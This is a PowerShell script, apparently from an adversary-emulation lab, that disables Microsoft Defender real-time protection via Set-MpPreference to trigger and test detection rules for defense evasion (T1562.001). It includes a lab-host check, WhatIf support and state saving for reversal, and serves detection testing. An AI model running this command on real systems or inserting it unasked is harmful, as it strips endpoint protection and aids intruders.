<#
.SYNOPSIS
    KP-DECEIVE-RTP: turns off Microsoft Defender real-time protection on a Daredevil lab VM.

.DESCRIPTION
    Emulates T1562.001 with the built-in Set-MpPreference cmdlet. Expected telemetry:
    Defender Operational 5001 (real-time protection disabled) and 5007 (configuration
    changed), which DD-005 alerts on.

    Needs Tamper Protection OFF for the lab device. With it on, the change is silently blocked
    and Defender logs 5013 instead (that is KP-DECEIVE-TAMPER / DD-006); this script reports
    Blocked = $true in that case.

    The previous value is saved to -StatePath first so revert.ps1 restores exactly what was
    there. Refuses to run anywhere but a marked lab host.

.PARAMETER StatePath
    Where to save the pre-change setting for revert.ps1.

.EXAMPLE
    .\emulate.ps1 -WhatIf
#>
[CmdletBinding(SupportsShouldProcess)]
param(
    [string] $StatePath = (Join-Path $env:ProgramData 'Daredevil\kingpin\KP-DECEIVE-RTP.json')
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
if (-not (Get-Command Assert-LabHost -ErrorAction SilentlyContinue)) {
    . (Join-Path $PSScriptRoot '..\..\tools\LabCommon.ps1')
}

function Invoke-KpDeceiveRtp {
    [CmdletBinding(SupportsShouldProcess)]
    param([Parameter(Mandatory)][string] $StatePath)
    Assert-LabHost
    $before = [bool](Get-MpPreference).DisableRealtimeMonitoring
    if (-not $PSCmdlet.ShouldProcess('Microsoft Defender', 'Disable real-time protection')) { return }

    $folder = Split-Path -Parent $StatePath
    if (-not (Test-Path $folder)) { New-Item -ItemType Directory -Path $folder -Force | Out-Null }
    $state = [ordered]@{
        technique                 = 'KP-DECEIVE-RTP'
        DisableRealtimeMonitoring = $before
        savedAt                   = (Get-Date).ToUniversalTime().ToString('o')
    }
    $state | ConvertTo-Json | Set-Content -Path $StatePath -Encoding utf8

    Set-MpPreference -DisableRealtimeMonitoring $true
    $enabled = $true
    foreach ($attempt in 1..5) {
        $enabled = [bool](Get-MpComputerStatus).RealTimeProtectionEnabled
        if (-not $enabled) { break }
        Start-Sleep -Seconds 1
    }
    if ($enabled) {
        Write-Warning 'Real-time protection is still on: Tamper Protection probably blocked the change (expect Defender 5013, DD-006).'
    } else {
        Write-LabLog 'Real-time protection disabled (expect Defender 5001 and 5007, DD-005)'
    }
    [pscustomobject]@{ Technique = 'KP-DECEIVE-RTP'; Applied = -not $enabled; Blocked = $enabled }
}

if ($MyInvocation.InvocationName -ne '.') {
    Invoke-KpDeceiveRtp -StatePath $StatePath
}
